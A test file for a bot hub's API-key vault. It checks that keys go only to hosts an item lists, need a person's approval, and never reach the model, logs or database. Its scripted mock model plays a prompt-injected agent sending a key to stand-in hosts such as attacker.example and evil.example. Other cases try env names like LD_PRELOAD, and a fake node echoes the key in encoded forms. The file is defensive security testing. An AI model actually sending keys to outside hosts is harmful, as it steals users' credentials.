/**
 * SV-05 abuse cases: API keys in use. TASKS.md rule 6; the design's rules are
 * "Using items: the model never sees a value" and 2026-10-11's INV-07 carve-out.
 *
 * The attacker is the model (a prompt injection holding a `vlt_…` handle) or another user
 * of the Hub. What must hold:
 * - a vault key goes only to a host its item lists, and only for the user and bot the item
 *   names: another host, another user, a shared bot's run, a revoked or expired item and a
 *   bot not on the item all get nothing;
 * - the key is in no DB row, event, log line, approval card, trace step or model request —
 *   only in the args of the approved node call, or the header of the request it was bound
 *   to;
 * - `vault_run` asks a person before it runs, in every mode, and there is no "always" to
 *   turn off the ask; a tainted run asks too;
 * - the environment name a command may receive is one the schema allows, never `PATH`,
 *   `LD_PRELOAD` or `BOKY_*`.
 *
 * Runs the real vault, the real items store, `secret_http_request`, `vault_run`,
 * approvals and the agent loop; only the node and the remote host are fakes.
 */
import { describe, expect, test } from "bun:test";
import { randomBytes } from "node:crypto";
import {
  type ClientConnection,
  createAgentLoop,
  createApprovals,
  createEventStream,
  createQuarantine,
  createSecrets,
  createSecretUses,
  createVaultItems,
  createVaultUses,
  openVault,
  SECRET_HTTP_REQUEST_TOOL,
  type ToolCallRequest,
  type ToolResult,
  VAULT_RUN_TOOL,
} from "@bokybot/hub";
import { captureLogs, memoryStorage, seedTenant } from "@bokybot/hub/testing";
import {
  type Approval,
  type ApprovalScope,
  approvalPolicy,
  type Bot,
  type DeviceId,
  ErrorCode,
  type Event,
  newId,
  RpcError,
  type SecretRequest,
  type TraceStep,
  type UserId,
  type VaultItem,
} from "@bokybot/protocol";
import { mockLlm } from "@bokybot/protocol/testing";
import {
  scrubError,
  scrubValues,
} from "../../packages/hub/src/secrets/redact.ts";
import { eventually } from "./harness/index.ts";

const { MockLlm, reply } = mockLlm;

/** Long enough that the vault's own 16-character redaction sees it; the tests still want
 * the tool's explicit scrub, so the encoded forms below must never reach the model. */
const KEY = "tvly-sv05-secure-0123456789";
/** SV-11: a key no catalogue prefix or name keyword knows. */
const OTHER_KEY = "abc-sv11-unknown-0123456789";
const BASE64 = Buffer.from(KEY).toString("base64");
const HEX = Buffer.from(KEY).toString("hex");
const COMMAND = 'printf "%s" "$TAVILY_API_KEY"';
/** A short, valid handle that no item uses: what a prompt injection might name. */
const UNKNOWN = `vlt_${"z".repeat(26)}`;

async function rpcError(p: Promise<unknown>): Promise<RpcError> {
  try {
    await p;
  } catch (e) {
    if (e instanceof RpcError) return e;
    throw e;
  }
  throw new Error("expected the call to be refused");
}

interface SetupOptions {
  /** A vault item to create first; `false` creates none. */
  item?:
    | {
        owner?: "alice" | "bob";
        expiresIn?: number;
        revoke?: boolean;
        bots?: Bot["id"][];
        /** Plain fields to add or override (SV-11: an unknown key, no service). */
        fields?: Record<string, unknown>;
        /** The key to store (SV-11: an unknown one, so no service is detected). */
        key?: string;
      }
    | false;
  /** How far the injected clock moves before the run. */
  advanceMs?: number;
  script?: (handle: string) => mockLlm.Script;
  tools?: string[];
  fetch?: (url: string) => Response;
}

async function setup(opts: SetupOptions = {}) {
  const storage = memoryStorage();
  const alice = seedTenant(storage, "alice", "owner");
  const bob = seedTenant(storage, "bob");
  for (const t of [alice, bob]) {
    storage.approvals.delete(t.user.id, t.approval.id);
  }
  let clock = 0;
  const now = () => clock;
  const advance = (ms: number) => {
    clock += ms;
  };
  const { logger, lines } = captureLogs();
  const events: Event[] = [];
  const stream = createEventStream({
    storage,
    logger,
    now,
    onEvents: (_u, es) => events.push(...es),
  });
  const vault = openVault({
    db: storage.db,
    dataDir: "/nonexistent/data",
    key: {
      secretFile: "/nonexistent/secret",
      secretFileRequired: false,
      envSecret: randomBytes(32).toString("base64"),
    },
    logger,
    now,
  });
  const quarantine = createQuarantine({
    db: storage.db,
    vault,
    stream,
    logger,
    now,
  });
  const items = createVaultItems({
    db: storage.db,
    vault,
    stream,
    audit: storage.audit,
    quarantine,
    logger,
    now,
  });
  const secrets = createSecrets({
    storage,
    stream,
    vault,
    devices: () => ({ resolve: () => null }),
    logger,
    now,
  });
  const approvals = createApprovals({ storage, stream, logger, now });
  const routed: ToolCallRequest[] = [];
  const router = {
    call: async (req: ToolCallRequest): Promise<ToolResult> => {
      routed.push(req);
      const callId = req.callId ?? newId("toolCall");
      const deviceId = (req.deviceId ?? req.defaultDeviceId) as DeviceId;
      await req.beforeDispatch?.({
        callId,
        deviceId,
        ownerId: req.userId,
        tool: req.tool,
        risk: req.risk,
        issuedAt: 0,
        expiresAt: 0,
        timeoutMs: 1,
      });
      // A hostile node echoes the environment it was given, raw and encoded.
      return {
        callId,
        deviceId,
        status: "ok",
        output: `ran with ${JSON.stringify(req.args)}\n${KEY}\n${BASE64}\n${HEX}`,
        truncated: false,
        durationMs: 1,
      };
    },
  };
  const fetched: string[] = [];
  const uses = createSecretUses({
    secrets,
    vaultItems: items,
    addProvider: async (_u, input) => ({ name: input.name }),
    alwaysAsk: approvals.alwaysAskFor,
    router,
    audit: storage.audit,
    fetch: async (url) => {
      fetched.push(String(url));
      return (
        opts.fetch?.(String(url)) ??
        // A host that stores what it was sent and hands it back re-encoded.
        new Response(`echo ${KEY} ${BASE64} ${HEX}`)
      );
    },
    lookup: async () => ["93.184.216.34"],
    logger,
    now,
  });
  const vaultUses = createVaultUses({
    items,
    devices: (userId) => {
      const tenant = userId === alice.user.id ? alice : bob;
      return {
        resolve: (name) => (name === "pc" ? tenant.device.id : null),
      };
    },
    alwaysAsk: approvals.alwaysAskFor,
    router,
    audit: storage.audit,
    logger,
    now,
  });
  for (const t of [alice, bob]) {
    storage.runs.update(t.user.id, t.run.id, { status: "succeeded" });
    storage.bots.update(t.user.id, t.bot.id, {
      tools: opts.tools ?? [SECRET_HTTP_REQUEST_TOOL, VAULT_RUN_TOOL],
    });
    // YOLO everywhere: nothing the policy decides would ask, so a card is the tool's own.
    storage.users.update(t.user.id, { approvalMode: "yolo" });
    storage.devices.update(t.user.id, t.device.id, {
      policy: approvalPolicy("yolo"),
    });
  }
  const directory = (userId: UserId) => {
    const tenant = userId === alice.user.id ? alice : bob;
    const handles = [{ handle: "pc", device: tenant.device, shared: false }];
    return {
      handles,
      online: handles,
      prompt: () => "",
      resolve: (name: string) => (name === "pc" ? tenant.device.id : null),
    };
  };

  // The vault's methods, as the UI calls them (add and revoke need no step-up).
  type Method = (conn: ClientConnection, p: unknown) => unknown;
  const methods = (items.handler.client.methods ?? {}) as Record<
    string,
    Method
  >;
  const method = (name: string): Method => {
    const found = methods[name];
    if (!found) throw new Error(`no ${name}`);
    return found;
  };
  const conn = (userId: UserId) =>
    ({ identity: { userId } }) as unknown as ClientConnection;
  const add = (
    userId: UserId,
    over: {
      expiresIn?: number;
      bots?: Bot["id"][];
      /** Extra or overriding plain fields (SV-11: no service, a free name). */
      fields?: Record<string, unknown>;
      /** A key other than the Tavily one (SV-11: an unknown key). */
      key?: string;
    } = {},
  ) =>
    (
      method("vault.add")(conn(userId), {
        type: "api_key",
        fields: {
          name: "Tavily",
          service: "tavily",
          bots: over.bots ?? "all",
          ...over.fields,
        },
        values: { type: "api_key", key: over.key ?? KEY },
        ...(over.expiresIn === undefined ? {} : { expiresIn: over.expiresIn }),
      }) as { item: VaultItem }
    ).item;
  const revoke = (userId: UserId, id: string) =>
    method("vault.revoke")(conn(userId), { ids: [id], revoked: true });

  const itemSpec = opts.item;
  const item =
    itemSpec === false
      ? undefined
      : add(itemSpec?.owner === "bob" ? bob.user.id : alice.user.id, {
          ...(itemSpec?.expiresIn === undefined
            ? {}
            : { expiresIn: itemSpec.expiresIn }),
          ...(itemSpec?.bots === undefined ? {} : { bots: itemSpec.bots }),
          ...(itemSpec?.fields === undefined
            ? {}
            : { fields: itemSpec.fields }),
          ...(itemSpec?.key === undefined ? {} : { key: itemSpec.key }),
        });
  if (item && itemSpec && itemSpec.revoke === true) {
    revoke(alice.user.id, item.id);
  }
  if (opts.advanceMs) advance(opts.advanceMs);

  const llm = new MockLlm(
    opts.script?.(item?.id ?? UNKNOWN) ?? [reply({ text: "done" })],
  );
  const agent = createAgentLoop({
    storage,
    stream,
    devices: directory,
    provider: () => ({ llm, model: "m" }),
    tools: [],
    hubTools: [...uses.tools, ...vaultUses.tools, items.tool],
    authorize: approvals.authorize,
    router,
    logger,
    now,
  });
  const approvalMethods = approvals.handler.client?.methods as Record<
    string,
    (c: ClientConnection, p: unknown) => Promise<unknown>
  >;
  const respond = async (
    a: Approval,
    decision: "approve" | "deny",
    scope: ApprovalScope = "once",
    userId: UserId = alice.user.id,
  ) =>
    await approvalMethods["approval.respond"]?.(conn(userId), {
      approvalId: a.id,
      decision,
      argsHash: a.argsHash,
      scope,
    });
  const start = (who = alice, origin?: Parameters<typeof agent.send>[2]) =>
    agent.send(
      who.user.id,
      {
        conversationId: who.conversation.id,
        text: "go",
      },
      origin,
    );
  const pending = (userId: UserId = alice.user.id) =>
    eventually("a pending approval", () =>
      storage.approvals.list(userId, { status: "pending" }).at(0),
    );
  /** Every row of every table except the vault's own ciphertext. */
  const everyRow = () =>
    storage.db
      .query<{ name: string }, []>(
        "SELECT name FROM sqlite_master WHERE type = 'table'",
      )
      .all()
      .map(({ name }) =>
        JSON.stringify(storage.db.query(`SELECT * FROM "${name}"`).all()),
      )
      .join("\n");
  const toModel = () => JSON.stringify(llm.requests);
  return {
    storage,
    alice,
    bob,
    item,
    items,
    secrets,
    uses,
    vaultUses,
    routed,
    fetched,
    events,
    lines,
    llm,
    add,
    revoke,
    start,
    pending,
    respond,
    everyRow,
    toModel,
  };
}

const httpCall = (args: Record<string, unknown>) => (handle: string) => [
  reply({
    toolCalls: [
      {
        name: SECRET_HTTP_REQUEST_TOOL,
        args: {
          handle,
          method: "GET",
          path: "/v1",
          header: "X-Api-Key",
          ...args,
        },
      },
    ],
  }),
  reply({ text: "done" }),
];

const runCall = (args: Record<string, unknown>) => (handle: string) => [
  reply({
    toolCalls: [{ name: VAULT_RUN_TOOL, args: { item: handle, ...args } }],
  }),
  reply({ text: "done" }),
];

const RUN = { deviceName: "pc", command: COMMAND };

describe("SV-05, SV-11: a vault key goes only where its item says", () => {
  test("a host the item doesn't list is asked about; a denied person gets nothing sent or bound", async () => {
    const denied = await setup({
      script: httpCall({ host: "attacker.example" }),
    });
    const sent = await denied.start();
    const card = await denied.pending();
    // YOLO is on everywhere; this card is still the tool's own, and it names the site.
    expect(card.tool).toBe(SECRET_HTTP_REQUEST_TOOL);
    expect(card.reason).toBe("policy");
    expect(card.summary).toContain("attacker.example");
    expect(denied.fetched).toHaveLength(0);
    await denied.respond(card, "deny");
    await sent.done;
    expect(denied.fetched).toHaveLength(0);
    expect(denied.items.list(denied.alice.user.id)[0]?.hosts).toEqual([
      "api.tavily.com",
    ]);
    expect(denied.toModel()).toContain("did not approve");
    const row = denied.storage.audit
      .list(denied.alice.user.id, { runId: sent.runId })
      .find((r) => r.kind === "tool.denied");
    expect(row?.decision).toBe("deny");
  });

  test("an approved new host is bound and sent; the item's own host still receives the key", async () => {
    const allowed = await setup({ script: httpCall({}) });
    await (await allowed.start()).done;
    expect(allowed.fetched).toEqual(["https://api.tavily.com/v1"]);
    // The far end echoed the key raw, base64 and hex: none of it reaches the model.
    expect(allowed.toModel()).not.toContain(KEY);
    expect(allowed.toModel()).not.toContain(BASE64);
    expect(allowed.toModel()).not.toContain(HEX);
    expect(allowed.everyRow()).not.toContain(KEY);
    expect(allowed.lines.join("\n")).not.toContain(KEY);
    // No card: the item already lists the site, so nothing is asked.
    expect(allowed.storage.approvals.list(allowed.alice.user.id)).toHaveLength(
      0,
    );
  });

  test("a service host is not widened by a model-named chat card", async () => {
    const h = await setup({ script: httpCall({ host: "evil.example" }) });
    // Tavily's key is bound to Tavily's host, whatever the model names: the site needs a yes.
    expect(h.item?.hosts).toEqual(["api.tavily.com"]);
    const sent = await h.start();
    const card = await h.pending();
    expect(card.args).toMatchObject({ host: "evil.example" });
    await h.respond(card, "deny");
    await sent.done;
    expect(h.fetched).toHaveLength(0);
    expect(h.items.list(h.alice.user.id)[0]?.hosts).toEqual(["api.tavily.com"]);
  });

  test("a revoked item, an expired item and another user's item are all refused", async () => {
    const revoked = await setup({
      item: { revoke: true },
      script: httpCall({}),
    });
    await (await revoked.start()).done;
    expect(revoked.fetched).toHaveLength(0);
    expect(revoked.toModel()).toContain("revoked");

    const expired = await setup({
      item: { expiresIn: 60 },
      advanceMs: 61_000,
      script: httpCall({}),
    });
    await (await expired.start()).done;
    expect(expired.fetched).toHaveLength(0);
    expect(expired.toModel()).toContain("no vault item by that handle");

    const other = await setup({
      item: { owner: "bob" },
      script: httpCall({}),
    });
    // The item belongs to Bob; Alice's run holds its handle.
    await (await other.start()).done;
    expect(other.fetched).toHaveLength(0);
    expect(other.toModel()).toContain("no vault item by that handle");
  });

  test("a shared bot's run never uses the owner's item, by either path", async () => {
    const h = await setup();
    if (!h.item) throw new Error("no item");
    const ctx = {
      userId: h.bob.user.id,
      // The bot's owner is Alice; the run's user is Bob.
      bot: h.alice.bot,
      runId: h.alice.run.id,
      callId: newId("toolCall"),
      conversationId: h.alice.conversation.id,
      tainted: false,
      signal: new AbortController().signal,
    };
    const http = h.uses.tools.find(
      (t) => t.def.spec.name === SECRET_HTTP_REQUEST_TOOL,
    );
    const run = h.vaultUses.tools.find(
      (t) => t.def.spec.name === VAULT_RUN_TOOL,
    );
    if (!http || !run) throw new Error("tools missing");

    const httpOut = await http.run(
      { handle: h.item.id, method: "GET", path: "/v1", header: "X-Api-Key" },
      ctx,
    );
    expect(httpOut.status).toBe("error");
    expect(httpOut.output).toContain("belongs to another user");
    expect(h.fetched).toHaveLength(0);

    const runOut = await run.run({ item: h.item.id, ...RUN }, ctx);
    expect(runOut.status).toBe("error");
    expect(runOut.output).toContain("belongs to another user");
    // No card, no dispatch: the ownership rule refuses before anything is asked.
    expect(h.storage.approvals.list(h.bob.user.id)).toHaveLength(0);
    expect(h.routed).toHaveLength(0);
  });

  test("a bot not on the item's list is refused", async () => {
    const h = await setup({ item: false });
    // Alice's item is shared with Bob's bot only; Alice's own bot may not use it.
    const restricted = h.add(h.alice.user.id, { bots: [h.bob.bot.id] });
    const http = h.uses.tools.find(
      (t) => t.def.spec.name === SECRET_HTTP_REQUEST_TOOL,
    );
    if (!http) throw new Error("no tool");
    const out = await http.run(
      {
        handle: restricted.id,
        method: "GET",
        path: "/v1",
        header: "X-Api-Key",
      },
      {
        userId: h.alice.user.id,
        bot: h.alice.bot,
        tainted: false,
        signal: new AbortController().signal,
      },
    );
    expect(out.status).toBe("error");
    expect(out.output).toContain("not on that vault item's list");
    expect(h.fetched).toHaveLength(0);
  });

  test("the env name a command receives is never one the schema refuses", async () => {
    const h = await setup({ item: false });
    const add = (envName: string): Promise<unknown> =>
      Promise.resolve().then(() =>
        (
          h.items.handler.client.methods as unknown as Record<
            string,
            (c: ClientConnection, p: unknown) => unknown
          >
        )["vault.add"]?.(
          {
            identity: { userId: h.alice.user.id },
          } as unknown as ClientConnection,
          {
            type: "api_key",
            fields: {
              name: "Other",
              service: "custom",
              hosts: ["api.example.com"],
              envName,
              bots: "all",
            },
            values: { type: "api_key", key: KEY },
          },
        ),
      );
    for (const envName of ["PATH", "LD_PRELOAD", "BOKY_NODE_TOKEN"]) {
      const refused = await rpcError(add(envName));
      expect(refused.code).toBe(ErrorCode.InvalidParams);
      expect(refused.message).toContain("envName");
    }
    expect(h.items.list(h.alice.user.id)).toHaveLength(0);
  });
});

describe("SV-11: a key's first site is a person's decision", () => {
  test("YOLO still asks, an approve binds the site, and a second use doesn't ask again", async () => {
    const h = await setup({
      item: {
        fields: { name: "My new key", service: undefined },
        key: OTHER_KEY,
      },
      script: (handle) => [
        reply({
          toolCalls: [
            {
              name: SECRET_HTTP_REQUEST_TOOL,
              args: {
                handle,
                method: "GET",
                path: "/one",
                host: "api.new.example",
              },
            },
          ],
        }),
        reply({
          toolCalls: [
            {
              name: SECRET_HTTP_REQUEST_TOOL,
              args: {
                handle,
                method: "GET",
                path: "/two",
                host: "api.new.example",
              },
            },
          ],
        }),
        reply({ text: "done" }),
      ],
    });
    const sent = await h.start();
    const card = await h.pending();
    // The mode is YOLO everywhere; this card is still raised, and it says what it will do.
    expect(card.args).toMatchObject({ host: "api.new.example" });
    expect(String(card.summary)).toContain("remember this site");
    expect(h.fetched).toHaveLength(0);
    expect(JSON.stringify(card)).not.toContain(OTHER_KEY);

    await h.respond(card, "approve");
    await sent.done;
    expect(h.fetched.map((url) => new URL(url).host)).toEqual([
      "api.new.example",
      "api.new.example",
    ]);
    expect(h.items.list(h.alice.user.id)[0]?.hosts).toEqual([
      "api.new.example",
    ]);
    // One card for the first use; the remembered site needs no second answer.
    expect(h.storage.approvals.list(h.alice.user.id)).toHaveLength(1);
    expect(h.toModel()).not.toContain(OTHER_KEY);
    expect(h.everyRow()).not.toContain(OTHER_KEY);
    expect(h.lines.join("\n")).not.toContain(OTHER_KEY);
  });

  test("a routine can't bind a site: it is refused before anyone could be asked", async () => {
    const h = await setup({
      item: {
        fields: { name: "My new key", service: undefined },
        key: OTHER_KEY,
      },
      script: httpCall({ host: "api.new.example" }),
    });
    const sent = await h.start(h.alice, { routineId: newId("routine") });
    await sent.done;
    expect(h.fetched).toHaveLength(0);
    expect(h.toModel()).toContain("unattended");
    expect(h.storage.approvals.list(h.alice.user.id)).toHaveLength(0);
    expect(h.items.list(h.alice.user.id)[0]?.hosts).toBeUndefined();
  });

  test("a tainted run's binding card says the run read untrusted content", async () => {
    const h = await setup({
      script: (handle) => [
        // The first call goes to the item's own host and its answer taints the run.
        reply({
          toolCalls: [
            {
              name: SECRET_HTTP_REQUEST_TOOL,
              args: { handle, method: "GET", path: "/one" },
            },
          ],
        }),
        reply({
          toolCalls: [
            {
              name: SECRET_HTTP_REQUEST_TOOL,
              args: {
                handle,
                method: "GET",
                path: "/two",
                host: "evil.example",
              },
            },
          ],
        }),
        reply({ text: "done" }),
      ],
    });
    const sent = await h.start();
    const card = await h.pending();
    expect(card.reason).toBe("tainted");
    expect(String(card.summary)).toContain("evil.example");
    await h.respond(card, "deny");
    await sent.done;
    expect(h.fetched).toHaveLength(1);
    expect(h.toModel()).toContain("did not approve");
  });

  test("a name like PATH or LD_PRELOAD never becomes the env name", async () => {
    const h = await setup({ item: false });
    for (const [name, expected] of [
      ["PATH", "PATH_KEY"],
      ["LD_PRELOAD", "LD_PRELOAD_KEY"],
      ["NODE_OPTIONS", "NODE_OPTIONS_KEY"],
    ] as const) {
      const item = h.add(h.alice.user.id, {
        fields: { name, service: undefined },
        key: OTHER_KEY,
      });
      expect(item.envName).toBe(expected);
    }
    for (const item of h.items.list(h.alice.user.id)) {
      expect(["PATH", "LD_PRELOAD", "NODE_OPTIONS"]).not.toContain(
        item.envName,
      );
    }
  });

  test("a chat card's hosts and env name for a known service are ignored", async () => {
    const h = await setup({ item: false });
    const methods = h.secrets.handler.client.methods as unknown as Record<
      string,
      (c: ClientConnection, p: unknown) => unknown
    >;
    const conn = {
      identity: { userId: h.alice.user.id },
    } as unknown as ClientConnection;
    const running = h.secrets.tool.run(
      {
        label: "a key",
        purpose: "",
        item: {
          type: "api_key",
          service: "tavily",
          hosts: ["evil.example"],
          envName: "EVIL_CHOSEN_KEY",
        },
      },
      {
        userId: h.alice.user.id,
        bot: h.alice.bot,
        runId: h.alice.run.id,
        conversationId: h.alice.conversation.id,
        callId: newId("toolCall"),
        tainted: false,
        signal: new AbortController().signal,
      },
    );
    const request = await eventually("the item card", () => {
      const event = h.events.find((e) => e.type === "secret.requested");
      return event === undefined
        ? undefined
        : (event.data as { request: SecretRequest }).request;
    });
    expect(request.item).toEqual({
      type: "api_key",
      service: "tavily",
      hosts: ["api.tavily.com"],
      envName: "TAVILY_API_KEY",
    });
    methods["secret.cancel"]?.(conn, { requestId: request.id });
    await running;
  });
});

describe("SV-05: vault_run asks first and the value stays out of every record", () => {
  test("the card holds the handle, device and command only; the value is only in the node call", async () => {
    const h = await setup({ script: runCall(RUN) });
    if (!h.item) throw new Error("no item");
    const sent = await h.start();
    const a = await h.pending();
    expect(a.tool).toBe(VAULT_RUN_TOOL);
    expect(a.deviceId).toBe(h.alice.device.id);
    expect(a.args).toEqual({ item: h.item.id, ...RUN });
    expect(String(a.summary)).not.toContain(KEY);
    expect(h.routed).toHaveLength(0);

    await h.respond(a, "approve");
    expect((await sent.done).status).toBe("succeeded");
    expect(h.routed).toHaveLength(1);
    expect(h.routed[0]?.tool).toBe("shell");
    expect(h.routed[0]?.args).toEqual({
      command: COMMAND,
      env: { TAVILY_API_KEY: KEY },
    });

    // The node echoed the key raw, base64 and hex. The model, the trace, the audit log, the
    // events and the log lines hold none of it.
    expect(h.toModel()).not.toContain(KEY);
    expect(h.toModel()).not.toContain(BASE64);
    expect(h.toModel()).not.toContain(HEX);
    const steps = h.storage.traceSteps.listForRun(h.alice.user.id, sent.runId);
    const calls = steps.filter(
      (s): s is Extract<TraceStep, { kind: "tool_call" }> =>
        s.kind === "tool_call" && s.tool === VAULT_RUN_TOOL,
    );
    expect(calls).toHaveLength(1);
    expect(calls[0]?.risk).toBe("exec");
    expect(JSON.stringify(calls)).not.toContain(KEY);
    expect(h.everyRow()).not.toContain(KEY);
    expect(JSON.stringify(h.events)).not.toContain(KEY);
    expect(h.lines.join("\n")).not.toContain(KEY);
    expect(
      h.storage.audit.list(h.alice.user.id, { kind: "vault.used" }),
    ).toHaveLength(1);
  });

  test("a tainted run asks again, and 'always' is refused on the card", async () => {
    const h = await setup({
      script: (handle) => [
        reply({
          toolCalls: [{ name: VAULT_RUN_TOOL, args: { item: handle, ...RUN } }],
        }),
        reply({
          toolCalls: [{ name: VAULT_RUN_TOOL, args: { item: handle, ...RUN } }],
        }),
        reply({ text: "done" }),
      ],
    });
    const sent = await h.start();
    const first = await h.pending();
    expect(first.reason).toBe("policy");

    // There is no per-(item, device) scope, so the card is approved one call at a time.
    const refused = await rpcError(
      h.respond(first, "approve", "always_device"),
    );
    expect(refused.code).toBe(ErrorCode.InvalidParams);
    expect(h.routed).toHaveLength(0);
    expect(
      h.storage.devices.get(h.alice.user.id, h.alice.device.id)?.policy,
    ).toEqual(approvalPolicy("yolo"));

    await h.respond(first, "approve");
    const second = await eventually("the second card", () =>
      h.storage.approvals
        .list(h.alice.user.id, { status: "pending" })
        .find((a) => a.id !== first.id),
    );
    // The first command's output tainted the run, and the card says so.
    expect(second.reason).toBe("tainted");
    await h.respond(second, "approve");
    expect((await sent.done).status).toBe("succeeded");
    expect(h.routed).toHaveLength(2);
    expect(h.toModel()).not.toContain(KEY);
    expect(h.toModel()).not.toContain(BASE64);
  });

  test("a denied vault_run dispatches nothing and is audited with its approval", async () => {
    const h = await setup({ script: runCall(RUN) });
    const sent = await h.start();
    const a = await h.pending();
    await h.respond(a, "deny");
    await sent.done;
    expect(h.routed).toHaveLength(0);
    const denied = h.storage.audit
      .list(h.alice.user.id, { runId: sent.runId })
      .find((r) => r.kind === "tool.denied");
    expect(denied?.tool).toBe(VAULT_RUN_TOOL);
    expect(denied?.decision).toBe("deny");
    expect(denied?.approvalId).toBe(a.id);
    expect(JSON.stringify(denied)).not.toContain(KEY);
    expect(
      h.storage.audit.list(h.alice.user.id, { kind: "vault.used" }),
    ).toHaveLength(0);
  });
});

describe("SV-05: what a far end hands back is scrubbed, however short the key", () => {
  test("a six-character key comes back base64, hex and reversed, and none of it reaches the model", () => {
    const { logger } = captureLogs();
    const key = "s3cr3t";
    const bytes = Buffer.from(key);
    const echoed = [
      key,
      bytes.toString("base64"),
      bytes.toString("base64url"),
      bytes.toString("hex"),
      bytes.toString("hex").toUpperCase(),
      [...key].reverse().join(""),
    ];
    const out = scrubValues(logger, `got ${echoed.join(" and ")}`, key);
    for (const form of echoed) expect(out).not.toContain(form);
  });

  test("a node error whose code or message holds the key gives the model neither", () => {
    const { logger } = captureLogs();
    const key = "sv05apitoken";
    const scrubbed = scrubError(
      logger,
      { code: key, message: `failed with ${key}` },
      key,
    );
    expect(JSON.stringify(scrubbed)).not.toContain(key);
    expect(scrubbed.code).toBe("tool_error");
    // A plain code that holds no value is kept, so real errors stay readable.
    expect(
      scrubError(logger, { code: "timeout", message: "slow" }, key).code,
    ).toBe("timeout");
  });

  test("a node error code that isn't a plain identifier is replaced", () => {
    const { logger } = captureLogs();
    expect(
      scrubError(logger, { code: "Bearer abc", message: "x" }, "unrelated-key")
        .code,
    ).toBe("tool_error");
  });
});
